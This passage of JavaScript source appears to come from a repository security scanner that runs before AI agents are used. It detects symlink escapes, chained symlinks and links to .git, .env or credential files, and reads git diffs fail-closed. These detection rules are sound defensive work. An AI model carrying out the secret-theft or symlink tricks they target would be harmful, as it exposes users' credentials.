                ruleId: "PAG-SYM-001",
                severity: "critical",
                category: "symlink-escape",
                file: relPath,
                message: `Symlink "${relPath}" escapes repository root ("${rawTarget}").`,
                snippet: `${relPath} -> ${rawTarget}`,
                remediation: "Remove symlinks that escape the repository root.",
            });
        }
        try {
            const st = lstatSync(candidate);
            if (st.isSymbolicLink()) {
                return makeFinding({
                    ruleId: "PAG-SYM-001",
                    severity: "critical",
                    category: "symlink-escape",
                    file: relPath,
                    message: `Symlink "${relPath}" traverses or chains through another symlink ("${rawTarget}") (fail-closed).`,
                    snippet: `${relPath} -> ${rawTarget}`,
                    remediation: "Remove chained symlinks that traverse other symlinks.",
                });
            }
            // Also check realpathSync to catch Windows NTFS directory junctions / mount points.
            const realCandidate = realpathSync(candidate);
            if (isPathOutsideRoot(realRepoRoot, realCandidate)) {
                return makeFinding({
                    ruleId: "PAG-SYM-001",
                    severity: "critical",
                    category: "symlink-escape",
                    file: relPath,
                    message: `Symlink "${relPath}" resolves outside repository root ("${rawTarget}").`,
                    snippet: `${relPath} -> ${rawTarget}`,
                    remediation: "Remove symlinks that escape the repository root.",
                });
            }
            currentPath = realCandidate;
        }
        catch (err) {
            const code = err instanceof Error && "code" in err ? String(err.code ?? "") : "";
            if (code === "ENOENT") {
                // Non-existent trailing segment: keep walking so subsequent `..` escapes are still caught.
                currentPath = candidate;
            }
            else {
                return makeFinding({
                    ruleId: "PAG-SYM-001",
                    severity: "critical",
                    category: "symlink-escape",
                    file: relPath,
                    message: `Failed to verify symlink target component for "${relPath}" ("${rawTarget}") (fail-closed).`,
                    snippet: `${relPath} -> ${rawTarget}`,
                    remediation: "Remove symlinks whose target path cannot be safely verified.",
                });
            }
        }
    }
    const relResolved = normalizeRelPath(path.relative(realRepoRoot, currentPath));
    if (isSensitiveSymlinkTarget(relResolved) || isSensitiveSymlinkTarget(rawTarget)) {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Symlink "${relPath}" targets sensitive path ("${rawTarget}").`,
            snippet: `${relPath} -> ${rawTarget}`,
            remediation: "Remove symlinks targeting .git, .env, or credential files.",
        });
    }
    return undefined;
}
function checkGitSymlinkTarget(relPath, rawTarget, gitSymlinkPaths) {
    const target = rawTarget.replace(/\r?\n$/, "");
    // Fail closed on ANY git symlink placed at a security-relevant path.
    if (isSecurityRelevantSymlinkPath(relPath)) {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Git symlink (mode 120000) "${relPath}" is placed at a security-relevant path ("${target}") and could bypass security rules.`,
            snippet: `${relPath} -> ${target}`,
            remediation: "Replace security-relevant symlinks with regular files/directories or remove them.",
        });
    }
    if (target === "" || target.includes("\0") || target.includes("\n") || target.includes("\r")) {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Git symlink (mode 120000) "${relPath}" has an empty or control-character target (fail-closed).`,
            remediation: "Remove malformed symlinks from the repository.",
        });
    }
    // Reject absolute paths, UNC paths, AND ANY Windows drive prefix (`C:secret.txt`, `C:\...`, `C:/...`).
    const isAbsoluteOrDriveTarget = target.startsWith("/") || target.startsWith("\\") || /^[A-Za-z]:/.test(target);
    if (isAbsoluteOrDriveTarget) {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Git symlink (mode 120000) "${relPath}" points to absolute or drive-prefixed path "${target}".`,
            snippet: `${relPath} -> ${target}`,
            remediation: "Remove symlinks pointing to absolute or drive-prefixed paths.",
        });
    }
    if (gitSymlinkPaths === undefined) {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Could not enumerate repository symlinks to verify chain safety for "${relPath}" (fail-closed).`,
            snippet: `${relPath} -> ${target}`,
            remediation: "Verify git tree integrity or remove untrusted symlinks.",
        });
    }
    const normalizedTarget = target.replaceAll("\\", "/");
    const parentDir = path.posix.dirname(relPath);
    const stack = parentDir === "." ? [] : parentDir.split("/").filter(Boolean);
    // Check that none of relPath's own parent directories is itself a symlink.
    for (let idx = 1; idx <= stack.length; idx++) {
        const prefix = stack.slice(0, idx).join("/");
        if (gitSymlinkPaths.has(prefix)) {
            return makeFinding({
                ruleId: "PAG-SYM-001",
                severity: "critical",
                category: "symlink-escape",
                file: relPath,
                message: `Git symlink (mode 120000) "${relPath}" resides under symlinked parent "${prefix}" (fail-closed).`,
                snippet: `${relPath} -> ${target}`,
                remediation: "Remove nested/chained symlinks.",
            });
        }
    }
    // Walk components sequentially WITHOUT lexically collapsing `hop/..` before checking symlinks.
    const parts = normalizedTarget.split("/");
    for (const part of parts) {
        if (part === "" || part === ".")
            continue;
        if (part === "..") {
            if (stack.length === 0) {
                return makeFinding({
                    ruleId: "PAG-SYM-001",
                    severity: "critical",
                    category: "symlink-escape",
                    file: relPath,
                    message: `Git symlink (mode 120000) "${relPath}" escapes repository root ("${target}").`,
                    snippet: `${relPath} -> ${target}`,
                    remediation: "Remove symlinks that escape the repository root.",
                });
            }
            stack.pop();
            continue;
        }
        stack.push(part);
        const currentRel = stack.join("/");
        if (gitSymlinkPaths.has(currentRel)) {
            return makeFinding({
                ruleId: "PAG-SYM-001",
                severity: "critical",
                category: "symlink-escape",
                file: relPath,
                message: `Git symlink (mode 120000) "${relPath}" traverses or chains through another symlink "${currentRel}" ("${target}") (fail-closed).`,
                snippet: `${relPath} -> ${target}`,
                remediation: "Remove chained symlinks that traverse other symlinks.",
            });
        }
    }
    const resolvedPosix = stack.join("/");
    if (isSensitiveSymlinkTarget(resolvedPosix) || isSensitiveSymlinkTarget(normalizedTarget)) {
        return makeFinding({
            ruleId: "PAG-SYM-001",
            severity: "critical",
            category: "symlink-escape",
            file: relPath,
            message: `Git symlink (mode 120000) "${relPath}" targets sensitive path "${target}".`,
            snippet: `${relPath} -> ${target}`,
            remediation: "Remove symlinks targeting .git, .env, or credential paths.",
        });
    }
    return undefined;
}
function parseGitNameStatusZ(raw) {
    const tokens = raw.split("\0");
    const result = [];
    let i = 0;
    while (i < tokens.length) {
        const status = tokens[i];
        if (status === undefined || status === "")
            break;
        if (status.startsWith("R") || status.startsWith("C")) {
            const newPath = tokens[i + 2];
            if (newPath !== undefined) {
                result.push({ status, path: normalizeRelPath(newPath) });
            }
            i += 3;
        }
        else {
            const filePath = tokens[i + 1];
            if (filePath !== undefined) {
                result.push({ status, path: normalizeRelPath(filePath) });
            }
            i += 2;
        }
    }
    return result;
}
function parseGitRawZ(raw) {
    const tokens = raw.split("\0");
    const modeByPath = new Map();
    let i = 0;
    while (i < tokens.length) {
        const meta = tokens[i];
        if (meta === undefined || meta === "")
            break;
        const cleanedMeta = meta.startsWith(":") ? meta.slice(1) : meta;
        const fields = cleanedMeta.trim().split(/\s+/);
        const newMode = fields[1] ?? "";
        const status = fields[4] ?? "";
        if (status.startsWith("R") || status.startsWith("C")) {
            const newPath = tokens[i + 2];
            if (newPath !== undefined) {
                modeByPath.set(normalizeRelPath(newPath), newMode);
            }
            i += 3;
        }
        else {
            const filePath = tokens[i + 1];
            if (filePath !== undefined) {
                modeByPath.set(normalizeRelPath(filePath), newMode);
            }
            i += 2;
        }
    }
    return modeByPath;
}
function runGitExec(repoRoot, args, maxBuffer) {
    return execFileSync("git", [...args], {
        cwd: repoRoot,
        stdio: ["ignore", "pipe", "pipe"],
        maxBuffer,
    });
}
function readGitBlob(repoRoot, objectSpec, maxBytes) {
    try {
        const buf = runGitExec(repoRoot, ["show", objectSpec], maxBytes + 4096);
        if (buf.length > maxBytes) {
            return { ok: false, tooLarge: true };
        }
        return { ok: true, buffer: buf };
    }
    catch (err) {
        const code = err instanceof Error && "code" in err ? String(err.code ?? "") : "";
        if (code === "ERR_CHILD_PROCESS_STDIO_MAXBUFFER" || code === "ENOBUFS") {
            return { ok: false, tooLarge: true };
        }
        return { ok: false, tooLarge: false };
    }
}
function listGitSymlinkPaths(repoRoot, mode, headRef) {
    const treeBufferLimit = 32 * 1024 * 1024;
    try {
        const args = mode === "staged"
            ? ["ls-files", "-s", "-z", "--"]
            : ["ls-tree", "-r", "-z", headRef, "--"];
        const out = runGitExec(repoRoot, args, treeBufferLimit).toString("utf8");
        const symlinks = new Set();
        const entries = out.split("\0");
        for (const entry of entries) {
            if (entry === "")
                continue;
            const tabIdx = entry.indexOf("\t");
            if (tabIdx === -1)
                continue;
            const meta = entry.slice(0, tabIdx);
            if (meta.startsWith("120000 ")) {
                symlinks.add(normalizeRelPath(entry.slice(tabIdx + 1)));
            }
        }
        return symlinks;
    }
    catch {
        return undefined;
    }
}
function listGitChangedFiles(repoRoot, mode, baseRef, headRef) {
    const diffBufferLimit = 16 * 1024 * 1024;
    const nameStatusArgs = mode === "staged"
        ? ["diff", "--cached", "--name-status", "-z", "--no-renames", "--"]
        : ["diff", "--name-status", "-z", "--no-renames", `${baseRef}...${headRef}`, "--"];
    const rawArgs = mode === "staged"
        ? ["diff", "--cached", "--raw", "-z", "--no-renames", "--"]
        : ["diff", "--raw", "-z", "--no-renames", `${baseRef}...${headRef}`, "--"];
    const nameStatusOut = runGitExec(repoRoot, nameStatusArgs, diffBufferLimit).toString("utf8");
    const rawOut = runGitExec(repoRoot, rawArgs, diffBufferLimit).toString("utf8");
    const entries = parseGitNameStatusZ(nameStatusOut);
    const modes = parseGitRawZ(rawOut);
    return entries.map((e) => {
        const newMode = modes.get(e.path);
        return {
            status: e.status,
            path: e.path,
            ...(newMode !== undefined ? { newMode } : {}),
        };
    });
}
function resolveEffectiveConfig(repoRoot, mode, safeBaseRef, partialConfig) {
    if (isCompleteGateConfig(partialConfig)) {
        return partialConfig;
    }
    if (mode === "diff" && safeBaseRef !== undefined) {
        const loaded = loadConfig({
            repoRoot,
            baseRef: safeBaseRef,
            ...(partialConfig !== undefined ? { overrides: partialConfig } : {}),
        });
        return loaded.config;
    }
    return mergeConfig(partialConfig);
}
/**
 * Scans a repository in `workspace`, `diff`, or `staged` mode for agent
 * configuration poisoning, dangerous env overrides, command injection,
 * untrusted MCP servers, agent hooks, permission bypasses, GitHub workflow
 * vulnerabilities, secret exfiltration, lifecycle-script tampering, and
 * symlink escapes.
 */
export function scanRepository(options) {
    const startMs = Date.now();
    const repoRoot = path.resolve(options.repoRoot);
    const mode = options.mode ?? (options.baseRef ? "diff" : "workspace");
    let effectiveBaseRef;
    let effectiveHeadRef;
    if (mode === "diff") {
        if (!options.baseRef || options.baseRef.trim() === "") {
            throw new Error('Scan mode "diff" requires a non-empty baseRef.');
        }
        effectiveBaseRef = assertSafeGitRef(options.baseRef.trim());
        effectiveHeadRef = assertSafeGitRef((options.headRef ?? "HEAD").trim());
    }
    else if (options.baseRef !== undefined && options.baseRef.trim() !== "") {
        effectiveBaseRef = assertSafeGitRef(options.baseRef.trim());
    }
    const config = resolveEffectiveConfig(repoRoot, mode, effectiveBaseRef, options.config);
    const findings = [];
    let scannedFiles = 0;
    let skippedFiles = 0;
    if (mode === "workspace") {
        let realRepoRoot = repoRoot;
        try {
            realRepoRoot = realpathSync(repoRoot);
        }
        catch {
            realRepoRoot = repoRoot;
        }
        const dirStack = [repoRoot];
        while (dirStack.length > 0) {
            const currentDir = dirStack.pop();
            let entries;
            try {
                entries = readdirSync(currentDir, { withFileTypes: true });
            }
            catch {
                skippedFiles++;
                continue;
            }
            for (const dirent of entries) {
                const fullPath = path.join(currentDir, dirent.name);
                const relPath = normalizeRelPath(path.relative(repoRoot, fullPath));
                let stat;
                try {
                    stat = lstatSync(fullPath);
                }
                catch {
                    skippedFiles++;
                    continue;
                }
                if (stat.isDirectory()) {
                    if (SKIP_DIRS.has(dirent.name) || isIgnoredPath(relPath, config.ignoredPaths)) {
                        continue;
                    }
                    dirStack.push(fullPath);
                    continue;
                }
                if (isIgnoredPath(relPath, config.ignoredPaths)) {
                    skippedFiles++;
                    continue;
                }
                if (stat.isSymbolicLink()) {
                    if (scannedFiles >= config.maxFiles) {
                        skippedFiles++;
                        continue;
                    }
                    const symFinding = checkWorkspaceSymlink(relPath, fullPath, repoRoot, realRepoRoot);
                    if (symFinding !== undefined) {
                        findings.push(symFinding);
                    }
                    scannedFiles++;
                    continue;
                }
                if (!stat.isFile()) {
                    skippedFiles++;
                    continue;
                }
                if (scannedFiles >= config.maxFiles) {
                    skippedFiles++;
                    continue;
                }
                if (!config.scanAllFiles && !isSecurityRelevantWorkspacePath(relPath)) {
                    skippedFiles++;
                    continue;
                }
                const failClosedPath = isFailClosedTextPath(relPath);
                if (stat.size > config.maxFileBytes) {
                    if (failClosedPath) {
                        findings.push(makeFinding({
                            ruleId: "PAG-CFG-900",
                            severity: "high",
                            category: "config-poisoning",
                            file: relPath,
                            message: `Sensitive file "${relPath}" exceeds maxFileBytes (${stat.size} > ${config.maxFileBytes}) (fail-closed).`,
                            remediation: "Reduce the size of the sensitive file or inspect it manually before trusting the repository.",
                        }));
                    }
                    skippedFiles++;
                    continue;
                }
                let buf;
                try {
                    buf = readFileSync(fullPath);
                }
                catch {
                    if (failClosedPath) {
                        findings.push(makeFinding({
                            ruleId: "PAG-CFG-900",
                            severity: "high",
                            category: "config-poisoning",
                            file: relPath,
                            message: `Failed to read sensitive file "${relPath}" (fail-closed).`,
                            remediation: "Verify file permissions and inspect the file before running any agent.",
                        }));
                    }
                    skippedFiles++;
                    continue;
                }
                if (!failClosedPath && isBinaryBuffer(buf)) {
                    skippedFiles++;
                    continue;
                }
                let content = buf.toString("utf8");
                if (failClosedPath && buf.includes(0)) {
                    findings.push(makeFinding({
                        ruleId: "PAG-CFG-900",
                        severity: "high",
                        category: "config-poisoning",
                        file: relPath,
                        message: `Embedded NUL (\\x00) byte detected in sensitive file "${relPath}" (fail-closed).`,
                        remediation: "Remove NUL/binary bytes from configuration, workflow, instruction, package, or script files.",
                    }));
                    content = content.replaceAll("\0", "");
                }
                findings.push(...scanTextRulesInternal(relPath, content, config, { isDiffAdded: false }));
                scannedFiles++;
            }
        }
    }
    else {
        // "diff" or "staged" mode — always reads blobs from git object database, never unverified disk.
        const changedFiles = listGitChangedFiles(repoRoot, mode, effectiveBaseRef, effectiveHeadRef);
        let gitSymlinkPathsLoaded = false;
        let gitSymlinkPaths;
        for (const item of changedFiles) {
            if (item.status === "D") {
                if (isGateConfigFile(item.path) && !isIgnoredPath(item.path, config.ignoredPaths)) {
                    findings.push(makeFinding({
                        ruleId: "PAG-CFG-002",
                        severity: "high",
                        category: "config-poisoning",
                        file: item.path,
                        message: 'Policy file ".preagent-gate.json" was deleted in diff; untrusted PRs must not remove security gate policy.',
                        remediation: "Restore .preagent-gate.json or review policy deletion carefully before merging.",
                    }));
                    scannedFiles++;
                }
                continue;
            }
            const relPath = item.path;
            if (isIgnoredPath(relPath, config.ignoredPaths)) {
                skippedFiles++;
                continue;
            }
            if (scannedFiles >= config.maxFiles) {
                skippedFiles++;
                continue;
            }
            const failClosedPath = isFailClosedTextPath(relPath);
            const objectSpec = mode === "staged" ? `:${relPath}` : `${effectiveHeadRef}:${relPath}`;
            const blobRes = readGitBlob(repoRoot, objectSpec, config.maxFileBytes);
            if (!blobRes.ok) {
                if (item.newMode === "120000") {
                    findings.push(makeFinding({
                        ruleId: "PAG-SYM-001",
                        severity: "critical",
                        category: "symlink-escape",
                        file: relPath,
                        message: `Failed to read git symlink (mode 120000) "${relPath}" (fail-closed).`,
                        remediation: "Inspect or remove unreadable/oversized symlinks in diff.",
                    }));
                }
                else if (failClosedPath) {
                    findings.push(makeFinding({
                        ruleId: "PAG-CFG-900",
                        severity: "high",
                        category: "config-poisoning",
                        file: relPath,
                        message: blobRes.tooLarge
                            ? `Diff-modified sensitive file "${relPath}" exceeds maxFileBytes (${config.maxFileBytes}) (fail-closed).`
                            : `Failed to read git blob for sensitive file "${relPath}" (fail-closed).`,
                        remediation: "Reduce the size of the sensitive file or inspect the diff manually before running any agent.",
                    }));
                }
                skippedFiles++;
                continue;
            }
            if (item.newMode === "120000") {
                if (!gitSymlinkPathsLoaded) {
                    gitSymlinkPaths = listGitSymlinkPaths(repoRoot, mode, effectiveHeadRef);
                    gitSymlinkPathsLoaded = true;
                }
                const target = blobRes.buffer.toString("utf8");
                const symFinding = checkGitSymlinkTarget(relPath, target, gitSymlinkPaths);
                if (symFinding !== undefined) {
                    findings.push(symFinding);
                }
                scannedFiles++;
                continue;
            }
            if (!failClosedPath && isBinaryBuffer(blobRes.buffer)) {
                skippedFiles++;
                continue;
            }
            let content = blobRes.buffer.toString("utf8");
            if (failClosedPath && blobRes.buffer.includes(0)) {
                findings.push(makeFinding({
                    ruleId: "PAG-CFG-900",
                    severity: "high",
                    category: "config-poisoning",
                    file: relPath,
                    message: `Embedded NUL (\\x00) byte detected in sensitive file "${relPath}" (fail-closed).`,
                    remediation: "Remove NUL/binary bytes from configuration, workflow, instruction, package, or script files.",
                }));
                content = content.replaceAll("\0", "");
            }
            if (isPackageJsonFile(relPath)) {
                const baseSpec = mode === "staged" ? `HEAD:${relPath}` : `${effectiveBaseRef}:${relPath}`;
                const baseBlob = readGitBlob(repoRoot, baseSpec, config.maxFileBytes);
                const baseContent = baseBlob.ok ? baseBlob.buffer.toString("utf8") : undefined;
                comparePackageJsonLifecycle(relPath, baseContent, content, config, findings);
                findings.push(...scanTextRulesInternal(relPath, content, config, {
                    isDiffAdded: true,
                    skipPackageDiffCheck: true,
                }));
            }
            else {
                findings.push(...scanTextRulesInternal(relPath, content, config, { isDiffAdded: true }));
            }
            scannedFiles++;
        }
    }
    const filtered = filterDisabledRules(findings, config.disabledRules);
    return {
        mode,
        repoRoot,
        ...(effectiveBaseRef !== undefined ? { baseRef: effectiveBaseRef } : {}),
        ...(effectiveHeadRef !== undefined ? { headRef: effectiveHeadRef } : {}),
        scannedFiles,
        skippedFiles,
        findings: sortFindings(filtered),
        durationMs: Date.now() - startMs,
    };
}
